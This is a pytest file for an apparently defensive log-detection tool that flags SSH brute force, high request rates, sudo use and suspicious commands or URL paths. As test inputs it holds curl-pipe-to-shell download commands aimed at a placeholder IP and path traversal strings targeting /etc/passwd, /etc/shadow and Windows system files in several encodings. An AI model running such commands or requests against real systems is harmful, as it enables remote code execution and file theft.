"""Tests for the detector: rolling-window signals and candidate promotion."""

from sentinel.detect import Detector

from factories import execve, http_request, ssh_failed, ssh_success, sudo


def test_failed_login_promotes_with_signals():
    det = Detector()
    det.process(ssh_failed(ts=1000.0))
    cand = det.process(ssh_failed(ts=1001.0))
    assert cand is not None
    assert "ssh_failed" in cand.reasons
    assert cand.signals["failed_count"] == 2


def test_burst_signals_count_within_window():
    det = Detector(window_s=600)
    cands = [det.process(ssh_failed(ts=1000.0 + i)) for i in range(6)]
    assert all(c is not None for c in cands)
    assert cands[-1].signals["failed_count"] == 6


def test_distinct_users_tracked():
    det = Detector()
    det.process(ssh_failed(ts=1000.0, user="root"))
    det.process(ssh_failed(ts=1001.0, user="admin"))
    cand = det.process(ssh_failed(ts=1002.0, user="postgres"))
    assert cand.signals["distinct_users"] == 3


def test_window_prunes_old_failures():
    det = Detector(window_s=600)
    for i in range(4):
        det.process(ssh_failed(ts=1000.0 + i))
    cand = det.process(ssh_failed(ts=2000.0))  # 1000s later, outside window
    assert cand.signals["failed_count"] == 1


def test_success_not_candidate_but_feeds_signals():
    det = Detector()
    det.process(ssh_failed(ts=1000.0))
    assert det.process(ssh_success(ts=1010.0)) is None
    cand = det.process(ssh_failed(ts=1020.0))
    assert cand.signals["recent_success"] is True


def test_traversal_path_promotes():
    det = Detector()
    det.process(http_request(ts=1000.0, path="/index.html"))
    cand = det.process(http_request(ts=1001.0, path="/../../etc/passwd"))
    assert cand is not None
    assert "suspicious_path" in cand.reasons


def test_normal_requests_not_candidates():
    det = Detector()
    for i in range(10):
        assert det.process(http_request(ts=1000.0 + i, path=f"/page{i}.html")) is None


def test_rate_candidate_once_per_window():
    det = Detector(rate_threshold=15, window_s=600)
    rate_cands = []
    for i in range(18):
        cand = det.process(http_request(ts=1000.0 + i, path=f"/article/{i}"))
        if cand and "high_request_rate" in cand.reasons:
            rate_cands.append(cand)
    assert len(rate_cands) == 1
    assert rate_cands[0].signals["request_count"] == 16


def test_rate_candidate_survives_out_of_order_files():
    """Regression: replay ingests whole files, so a late-timestamp event from
    one IP must not pin the window cutoff for another IP's earlier events
    (a single global high-water mark would prune them all and the rate rule
    would never fire)."""
    det = Detector(rate_threshold=15, window_s=600)
    # A late event on another stream, ingested first (e.g. auth.log tail
    # ingested before an nginx.log that starts earlier in wall-clock time).
    det.process(http_request(ip="203.0.113.50", ts=9000.0, path="/late.html"))
    rate_cands = []
    for i in range(20):
        cand = det.process(http_request(ip="203.0.113.5", ts=1000.0 + i, path=f"/article/{i}"))
        if cand and "high_request_rate" in cand.reasons:
            rate_cands.append(cand)
    assert len(rate_cands) == 1
    assert rate_cands[0].signals["request_count"] == 16


def test_sudo_promotes():
    det = Detector()
    cand = det.process(sudo(ts=1000.0))
    assert cand is not None
    assert "sudo" in cand.reasons
    assert "suspicious_command_pattern" not in cand.reasons


def test_sudo_dangerous_command_flagged():
    det = Detector()
    cand = det.process(sudo(command="/usr/bin/curl http://203.0.113.99/payload.sh | /bin/sh", ts=1000.0))
    assert "suspicious_command_pattern" in cand.reasons


def test_suspicious_execve_promotes():
    det = Detector()
    cand = det.process(execve(command="sh -c curl http://203.0.113.99/p.sh|sh", ts=1000.0))
    assert cand is not None
    assert "suspicious_exec" in cand.reasons


def test_benign_execve_not_promoted():
    det = Detector()
    assert det.process(execve(command="ls -la /tmp", ts=1000.0)) is None


def test_double_encoded_traversal_promoted():
    """%252e decodes to %2e, then to '.'; two rounds must reveal the traversal."""
    det = Detector()
    cand = det.process(http_request(ts=1000.0, path="/%252e%252e%252fetc/passwd"))
    assert cand is not None
    assert "suspicious_path" in cand.reasons
    assert cand.signals["decoded_path"] == "/../etc/passwd"


def test_backslash_encoded_traversal_promoted():
    det = Detector()
    cand = det.process(http_request(ts=1000.0, path="/..%5c..%5cboot.ini"))
    assert cand is not None
    assert "suspicious_path" in cand.reasons
    assert cand.signals["decoded_path"] == "/../../boot.ini"


def test_literal_backslash_traversal_promoted():
    det = Detector()
    cand = det.process(http_request(ts=1000.0, path=r"/..\..\windows\win.ini"))
    assert cand is not None
    assert "suspicious_path" in cand.reasons


def test_partially_encoded_sensitive_path_promoted():
    """'/etc/%70asswd' only matches after decoding the 'p'."""
    det = Detector()
    cand = det.process(http_request(ts=1000.0, path="/etc/%70asswd"))
    assert cand is not None
    assert "suspicious_path" in cand.reasons
    assert cand.signals["decoded_path"] == "/etc/passwd"


def test_mixed_case_encoding_still_promoted():
    det = Detector()
    cand = det.process(http_request(ts=1000.0, path="/%2E%2E%2fetc/shadow"))
    assert cand is not None
    assert "suspicious_path" in cand.reasons


def test_benign_paths_never_decode_matched():
    det = Detector()
    for path in ("/index.html", "/healthz", "/api/v1/users", "/static/app.js", "/.."):
        assert det.process(http_request(ts=1000.0, path=path)) is None, path


def test_decode_is_bounded_and_safe():
    """A pathological stack of encodings must not hang or raise."""
    from sentinel.detect import decode_path

    assert decode_path("%" + "25" * 50 + "2e")  # returns something, never raises
    assert decode_path("%c0%ae%c0%ae/etc")  # overlong UTF-8, no exception
    assert decode_path("") == ""